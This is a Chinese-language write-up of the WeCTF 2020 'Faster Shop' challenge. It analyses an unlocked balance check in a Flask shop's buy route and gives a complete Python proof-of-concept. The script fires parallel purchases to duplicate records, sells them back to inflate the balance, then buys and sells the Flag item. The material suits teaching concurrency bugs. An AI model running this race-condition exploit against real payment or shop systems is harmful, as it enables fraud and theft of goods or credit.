# Faster Shop Writeup

## 题目信息
- 比赛：WeCTF 2020
- 类别：web, race-condition
- 分值：345
- 作者：shou
- 靶机地址：`http://target:1002`

## 应用结构概览

一个 Flask + peewee (SQLite) 的商店应用，用 **gunicorn 启动了 20 个 worker**（`Dockerfile`:
`gunicorn app:app --workers 20 --timeout 2 -b 0.0.0.0:1002`）。20 个独立进程处理请求，
是触发竞态的关键。

### 商品表（`app.py` 的 `initialize()`，按创建顺序得到自增 id）

| id | 名称         | 价格 |
|----|-------------|----|
| 1  | Galois Salad（页面上叫 Galois Milk） | 5  |
| 2  | Alpaca Salad | 20 |
| 3  | **Flag**     | 21 |

> 注意：**Flag 是 product id = 3**，价格 21。product id = 1 是最便宜的 Galois Salad（5 块）。
> 这一点非常关键，下面会解释为什么攻击目标是 `/buy/1` 而**不是** `/buy/3`。

### 路由

- `POST /`：登录/注册。表单字段 `username`、`password`。注册时新用户 `balance=20`，
  成功后设置 cookie `token=<uuid>`。
- `GET /`：已登录则展示余额、购买历史，并提供每个商品的「Buy」按钮和每条购买记录的「Sell」按钮。
- `POST /buy/<product_id>`：购买商品。
- `POST /sell/<purchase_id>`：出售（退回）某条购买记录。

## 漏洞分析

### 1. 竞态条件（TOCTOU）—— `API.buy()` 没有事务/锁

`buy()` 的核心逻辑（`app.py`）：

```python
@db.connection_context()
def buy(token, product_id):
    product_obj = Product.select().where(Product.id == product_id)[0]
    user_obj    = User.select().where(User.token == token)[0]

    if product_obj.price > user_obj.balance:        # ① 读余额做检查
        return False, "No money you have bro..."

    PurchaseLog.create(user_id=user_obj.id,
                       product_id=product_obj.id,
                       paid_amount=product_obj.price)  # ② 插入购买记录

    User.update(balance=user_obj.balance - product_obj.price)\
        .where(User.id == user_obj.id).execute()        # ③ 回写新余额
    return True, ""
```

①（读余额判断）与 ③（写新余额）之间**没有任何事务/行锁/原子性保证**。
20 个 gunicorn worker 是 20 个独立进程、各自独立的 SQLite 连接。当多个并发请求同时读到
**同一个旧余额**时，它们都能通过 ① 的检查、各自插入一条购买记录 ②，然后再各自把
`balance = 旧余额 - 价格` 写回（互相覆盖，最终只扣了一次钱）。

效果：**一次只扣一次钱，却生成 N 条购买记录**。这就是套利点。

### 2. Flag 的泄露点在 `sell()` 而不是 `buy()`

`sell()` 末尾（`app.py`）：

```python
User.update(balance=user_obj.balance + purchase_history_obj.paid_amount)\
    .where(User.id == user_obj.id).execute()
if purchase_history_obj.paid_amount == 21:          # Flag 的价格
    return False, f"Well, flag is {os.getenv('FLAG')}"  # ← flag 在这里返回
return True, ""
```

> **关键**：flag 不是「买到 Flag」就给，而是「**卖出一条 paid_amount == 21 的购买记录**」时，
> 作为 `sell` 的错误信息返回（HTTP body 直接是 `Well, flag is ***REDACTED***`）。
> 所以解题必须走到「能买到 id=3 的 Flag 并把它卖掉」这一步。

### 3. 为什么不能直接对 `/buy/3` 打竞态

初始 `balance=20`，Flag 价格 21。`buy()` 里 `if product_obj.price > user_obj.balance`
即 `21 > 20` 为真，**每个 worker 都会在 ① 直接 return "No money you have bro..."**，
连 ②/③ 都进不去——根本没有可被竞争的状态。所以必须先「凭空造钱」让余额 ≥ 21，
再去买 Flag。

## 完整解题流程

1. **注册/登录**：`POST /`，`username`/`password` 随意，拿 cookie 里的 `token`。
   此时 `balance=20`。
2. **竞态买便宜货套利**：对 `/buy/1`（Galois Salad，价 5）**并发**发 20 个请求。
   - 多个 worker 同时读到 `balance=20`，全部通过 `5 > 20`（假）的检查，
     各自插入一条 `paid_amount=5` 的购买记录，再把余额写成 `20-5=15`（互相覆盖）。
   - 结果：`balance` 大致降到 `15`，却多出 N 条 Galois Salad 记录（每条值 5）。
3. **卖掉这些记录回血**：对每条 `id` 发 `POST /sell/<purchase_log_id>`。
   每卖出一条余额 `+5`。卖完 N 条后 `balance = 15 + 5*N`（例如 N=20 时为 115），稳超 21。
4. **买 Flag**：`POST /buy/3`。余额 `-21`，生成一条 `paid_amount=21` 的购买记录。
5. **卖 Flag 记录取 flag**：对刚才那条 Flag 记录发 `POST /sell/<flag_log_id>`。
   因 `paid_amount==21`，服务器返回 `Well, flag is ***REDACTED***`，flag 就在响应体里。

> 若一次竞态套利不够（余额没到 21），重复「并发 `/buy/1` → 卖掉」这个循环即可，
> 每轮都能把余额往上推。`gunicorn 20 workers` 让竞态非常稳定，通常一轮就够了。

## 完整 PoC 脚本

下面脚本一键完成「注册 → 竞态买 Galois Salad → 卖回血 → 买 Flag → 卖 Flag 取 flag」。

```python
import re
import time
import requests
from multiprocessing import Process
from concurrent.futures import ThreadPoolExecutor

TARGET = "http://target:1002"
USERNAME = "race" + str(int(time.time()))
PASSWORD = "race"

s = requests.Session()

# 1) 注册/登录，拿 token
r = s.post(TARGET + "/", data={"username": USERNAME, "password": PASSWORD},
           allow_redirects=False)
token = r.cookies.get("token") or s.cookies.get("token")
if not token:
    # 重定向后的 Set-Cookie 可能在 s.cookies 里
    token = s.cookies.get("token")
assert token, "no token, login failed"
s.cookies.set("token", token)
print("[+] token:", token)

# 2) 并发买 product 1 (Galois Salad, 价 5)，制造竞态
def buy1():
    try:
        requests.post(TARGET + "/buy/1", cookies={"token": token},
                       allow_redirects=False)
    except Exception:
        pass

def race_buy1(n=20):
    procs = [Process(target=buy1) for _ in range(n)]
    for p in procs: p.start()
    for p in procs: p.join()

race_buy1(20)
time.sleep(0.5)

# 3) 解析购买历史，把 Galois Salad 记录全部卖掉回血
def get_purchase_ids():
    r = s.get(TARGET + "/", allow_redirects=False)
    # 每条购买记录有 <form action="/sell/ID" ...>
    ids = [int(x) for x in re.findall(r'/sell/(\d+)', r.text)]
    return ids

def sell(pid):
    try:
        r = requests.post(TARGET + f"/sell/{pid}", cookies={"token": token},
                           allow_redirects=False)
        return r.text
    except Exception:
        return ""

# 卖掉所有非 Flag 记录（paid 5 的）来回血；Flag 记录(paid 21)留给最后取 flag
for _ in range(5):  # 多轮，确保余额足够
    ids = get_purchase_ids()
    if not ids:
        race_buy1(20)
        time.sleep(0.3)
        continue
    with ThreadPoolExecutor(max_workers=20) as ex:
        ex.map(sell, ids)
    time.sleep(0.2)

# 4) 确认余额 >= 21，买 Flag (product id 3)
r = s.get(TARGET + "/", allow_redirects=False)
m = re.search(r'You have (\d+) bucks', r.text)
balance = int(m.group(1)) if m else 0
print("[+] balance before buying Flag:", balance)

while balance < 21:
    race_buy1(20)
    time.sleep(0.3)
    for pid in get_purchase_ids():
        sell(pid)
    r = s.get(TARGET + "/", allow_redirects=False)
    m = re.search(r'You have (\d+) bucks', r.text)
    balance = int(m.group(1)) if m else 0
    print("[+] balance now:", balance)

# 买 Flag
requests.post(TARGET + "/buy/3", cookies={"token": token}, allow_redirects=False)
time.sleep(0.3)

# 5) 卖掉那条 paid_amount==21 的 Flag 记录 → 拿到 flag
for pid in get_purchase_ids():
    resp = sell(pid)
    if "flag is" in resp or "we{" in resp or "flag{" in resp:
        print("[+] FLAG RESPONSE:", resp)
        break
    print("    sell", pid, "->", resp[:60])
```

## 备注 / 易错点

- **`/buy/1` 不是 Flag**。它是 Galois Salad（价 5）。Flag 是 `/buy/3`（价 21）。
  对 `/buy/3` 直接打竞态无效，因为初始余额 20 < 21，请求在余额检查处就被拒。
- **flag 来自 `sell` 的响应体**，不是来自 `buy`。`buy` 成功只是 302 跳转。
  必须卖掉那条 `paid_amount==21` 的记录，响应里才有 `Well, flag is ***REDACTED***`。
- gunicorn `--workers 20` 让竞态极易触发；若偶尔没生效，多跑几轮并发 `/buy/1` 即可。
- SQLite 在高并发下偶尔报 `database is locked`，忽略即可，总有请求能成功插入记录。
- 登录是「用户名不存在则注册」的逻辑，用户名要取唯一的以免和别人撞名。